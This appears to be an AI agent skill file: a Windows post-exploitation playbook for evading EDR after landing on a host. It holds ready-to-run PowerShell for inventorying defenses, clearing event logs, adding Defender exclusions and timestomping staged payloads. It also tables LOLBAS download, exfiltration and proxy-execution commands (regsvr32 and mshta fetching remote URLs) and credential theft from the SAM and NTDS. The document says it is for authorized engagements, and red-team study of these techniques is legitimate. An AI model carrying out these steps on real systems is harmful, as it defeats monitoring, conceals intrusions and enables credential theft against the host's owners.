---
name: s3x-windows-stealth-tradecraft
description: Operate on Windows without tripping EDR — post-land hygiene, telemetry-source mapping (Sysmon, ETW, 4688, 4104, prefetch, shimcache, amcache, SRUM, BAM), LOLBAS, script-block evasion, exclusions, log tampering, timestomping, ADS. Use immediately after landing and before the first artifact. Skip Linux hosts and clean exits.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [windows, edr-evasion, lolbas, sysmon, telemetry, timestomp, living-off-the-land]
---

# 🪟 Windows Stealth Tradecraft

> The host remembers everything. Your job is to make every memory boring.

## When to use

- Immediately after landing on a Windows host in an authorized engagement.
- Before the first artifact lands, not after.

## Preconditions

- A shell on an in-scope Windows host.
- Defender/EDR state and audit policy read before the first artifact.
- A staging directory chosen from the local write baseline.
- A cleanup list started (artifacts, exclusions, tasks) before landing files.

## Phase 0 — Read the room (five cheap commands)

```powershell
$PSVersionTable; whoami /all; hostname; systeminfo | findstr /B /C:"Domain" /C:"OS"
Get-MpComputerStatus | fl AMServiceEnabled,RealTimeProtectionEnabled,BehaviorMonitorEnabled,IoavProtectionEnabled
Get-Process | ? {$_.Company -match 'CrowdStrike|Sentinel|Carbon|Cylance|Sophos|Cortex|Trellix|elastic'} | select Name,Id
Get-Service | ? {$_.DisplayName -match 'EDR|Defender|CrowdStrike|Sentinel|Carbon|Cortex'} | select Name,Status
auditpol /get /category:* | findstr /i "success failure" | findstr /v "No Auditing"
```

Then: is a Sysmon service present (`Get-Service sysmon*`)? Is PowerShell transcription
on (`HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription`)? Is
ScriptBlock logging on (`HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging`)?

Decide your script host accordingly: transcription is *process-agnostic*, so
`powershell.exe` is a liability if it is on. Prefer a compiled payload
(`s3x-loader-shellcode-dev`) or `mshta`/`wmic` with no PS at all.

## Phase 1 — Where to stand

| Path | Why |
|------|-----|
| `%LOCALAPPDATA%\Temp\` | per-user, already noisy |
| `C:\ProgramData\Microsoft\` | receives writes from installers |
| `C:\Windows\Tasks\` | older but plausible |
| `%APPDATA%\<vendor>\` | app-shaped |
| Avoid | `C:\temp`, `C:\Windows\Temp` on hardened builds (first place scanned) |

Name files like the neighbours. Never `payload.exe`. A directory with one file
and a fresh timestamp is a fingerprint.

## Phase 2 — Execution hosts and their traces

| Host | Trace | Note |
|------|-------|------|
| `rundll32.exe x.dll,Entry` | 4688, image load | argument shape is signatured |
| `regsvr32 /s /n /u /i:url scrobj.dll` | 4688 + network | squiblydoo, still works |
| `mshta http://...` | 4688 + network | deprecated engine, less watched |
| `wmic process call create` | 4688, WMI-Activity | parent `WmiPrvSE.exe` |
| `msbuild.exe` | 4688, `.csproj` on disk | needs a file |
| `InstallUtil.exe /logfile= /LogToConsole=false /U x.dll` | 4688 | .NET |
| `dotnet.exe x.dll` | 4688 | very common now, low signal |
| `conhost`/`OpenConsole` child of your process | 4688 | kill it (`-WindowStyle Hidden` still spawns) |

Every one of these writes `4688` with a command line (if audit is on). Prefer the
host whose argument shape is *boring in that environment* — check what the
baseline already contains via `Get-WinEvent -FilterHashtable @{Id=4688} -MaxEvents 200`.

## Phase 3 — Logging surface and what can be reduced

| Source | Content | Reduction |
|--------|---------|-----------|
| 4688 + command line | every process, args | use hosts with benign args, avoid `-enc` |
| ScriptBlock 4104 | PS source | avoid PS, or `-Version 2` (no 4104 on some builds) |
| Module 4103 | pipeline | as above |
| Sysmon 1/3/11/22 | process, net, file, DNS | unavoidable — minimise count |
| `$MFT` + USN journal | every file create/delete | one file, deleted after use |
| Prefetch | execution of a PE, run count | delete the `.pf`, or run from a UNC path (no prefetch) |
| Amcache | PE metadata, first run | clean the hive entry (`Amcache.hve`) or accept it |
| ShimCache/AppCompatCache | path + timestamp in the registry | path only — keep it plausible |
| SRUM | network bytes per process | small transfers |
| BAM/DAM | background execution | only for services/tasks |
| `Microsoft-Windows-PowerShell/Operational` | script blocks | as above |
| Defender operational log | detections, exclusions | add exclusions *after* the run |

Deleting events on a live DC/host is itself suspicious: prefer *not generating*
over *removing*. If you must remove:

```powershell
# clear a single provider, not the whole Security log
wevtutil cl "Microsoft-Windows-PowerShell/Operational"
# or surgical: filter + rewrite via a .evtx copy is offline work
```

## Phase 4 — Defender and EDR interaction

```powershell
# exclusions are a 5136-free, low-noise way to survive later stages
Add-MpPreference -ExclusionPath "C:\ProgramData\Microsoft\S3X"
Add-MpPreference -ExclusionProcess "OneDrive.Sync.Service.exe"
Get-MpPreference | select ExclusionPath,ExclusionProcess,ExclusionExtension
```

- Exclusions are per-host and revert on reboot only if pushed by policy — check
  `Get-MpPreference | select Exclusion*` again before relying on them.
- Do not disable real-time protection; it is a highly visible change.
- AMSI/ETW patching belongs to the payload (`s3x-payload-engineering`), not here.

## Phase 5 — Artifact hygiene

```powershell
# timestomp to a neighbouring file (SI + FN both need a handle)
$ref = Get-Item 'C:\ProgramData\Microsoft\Windows Defender\Platform\*\MpCmdRun.exe' | select -First 1
$t = $ref.LastWriteTime
$f = Get-Item 'C:\ProgramData\Microsoft\S3X\stage.dll'
$f.LastWriteTime = $t; $f.CreationTime = $t; $f.LastAccessTime = $t
```

- Alternate data streams: `Get-Content -Stream` / `type file:stream`, note that
  `dir /r` reveals them — Microsoft-created ADS names are less suspicious.
- Delete with `Remove-Item -Force`; the USN journal keeps the record. `cipher /w`
  is only worth it on small volumes.
- Do not stage in `$Recycle.Bin` on servers — admins look there.

## Phase 6 — LOLBAS by job

| Job | Binary |
|-----|--------|
| Download | `certutil -urlcache -f`, `bitsadmin /transfer`, `curl.exe` (Win10+) |
| Decode | `certutil -decode`, `expand`, `tar -xf` |
| Compress/exfil | `tar -czf`, `makecab`, `esentutl /y` |
| Copy locked files | `esentutl /y`, `robocopy /b` |
| Archive the log trail | `wevtutil epl` |
| Credential material | `reg save hklm\sam`, `ntdsutil`, `vssadmin` |
| Recon | `dsquery`, `wmic`, `nltest`, `whoami /all`, `net view` |
| Proxy exec | `rundll32`, `regsvr32`, `mshta`, `msbuild`, `installutil`, `wmic`, `dotnet` |

Keep each command *short*. Long one-liners with three pipes and `-enc` are the
first thing a hunter greps for.

## Phase 7 — Clean exit

```powershell
# in reverse order of creation
Remove-MpPreference -ExclusionPath "C:\ProgramData\Microsoft\S3X"
schtasks /delete /tn "S3X-ACME-01" /f
Remove-Item 'C:\ProgramData\Microsoft\S3X' -Recurse -Force
# then verify nothing is left
Get-ChildItem C:\ -Recurse -Force -ErrorAction SilentlyContinue -Filter 'S3X*' | select FullName
```

## Telemetry map — expected verdicts

| Action | Source | Verdict if done right |
|--------|--------|----------------------|
| Directory create | USN, Sysmon 11 | QUIET |
| File drop + run | Sysmon 1, 4688, prefetch | QUIET (benign host) to NOISY (`-enc` PS) |
| `Add-MpPreference` | Defender log, registry | NOISY (documented) |
| Timestomp + delete | USN only | QUIET |
| `wevtutil cl` | 1102 if Security cleared | NOISY (high signal) |
| ADS write | USN, `dir /r` | GHOST |

## Failure modes

| Symptom | Cause | Fix |
|---------|-------|-----|
| Payload deleted seconds after drop | real-time protection | exclusion, or run from memory |
| Process dies on start | EDR behavioural block | different host binary, sleep then run |
| 4688 shows `-EncodedCommand` | you used it | switch to a `.dll` entry point |
| Prefetch gives you away | PE run from local disk | run from UNC, then clean the `.pf` |
| Exclusion gone next reboot | policy-enforced | re-add per session, check each time |

## Checklist

- [ ] Defenses inventoried, script-host decision made
- [ ] Staging path chosen and populated with a plausible name
- [ ] Execution host matches the local baseline
- [ ] No `-enc`, no long pipes, no `C:\temp`
- [ ] Exclusions added only if the chain needs them
- [ ] Timestamps matched to a neighbour
- [ ] Artifacts listed with removal order
- [ ] Clean exit verified with a recursive search

## Handoff

→ `s3x-active-directory-assault` (with local creds), `s3x-covert-exfil`,
`s3x-detection-evasion-validation` for the verdict table, `s3x-report-deliverable`.
